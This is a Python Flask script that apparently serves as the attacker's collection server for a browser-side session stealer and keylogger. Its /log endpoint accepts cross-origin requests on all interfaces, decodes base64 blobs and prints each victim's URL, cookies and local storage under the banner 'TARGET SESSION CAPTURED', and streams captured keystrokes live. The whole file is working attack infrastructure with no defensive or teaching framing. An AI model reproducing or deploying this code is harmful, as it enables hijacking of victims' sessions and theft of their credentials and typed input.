from flask import Flask, request
from flask_cors import CORS
import base64
import json

app = Flask(__name__)
CORS(app)

@app.route('/log')
def log():
    log_type = request.args.get('type')
    raw_data = request.args.get('data')

    if log_type == 'session':
        try:
            # Decode the Base64 JSON blob
            decoded_bytes = base64.b64decode(raw_data)
            decoded_str = decoded_bytes.decode('utf-8')
            data_obj = json.loads(decoded_str)
            
            print("\n" + "="*30)
            print("[!] TARGET SESSION CAPTURED")
            print(f"URL:     {data_obj.get('u')}")
            print(f"COOKIES: {data_obj.get('c')}")
            print(f"STORAGE: {data_obj.get('s')}")
            print("="*30 + "\n")
        except Exception as e:
            print(f"Error decoding session: {e}")

    elif log_type == 'keypress':
        # Print keystrokes in real-time on one line
        print(raw_data, end='', flush=True)

    return "", 204

if __name__ == '__main__':
    # Listen on all interfaces so it can be reached from other devices
    app.run(host='0.0.0.0', port=5000)

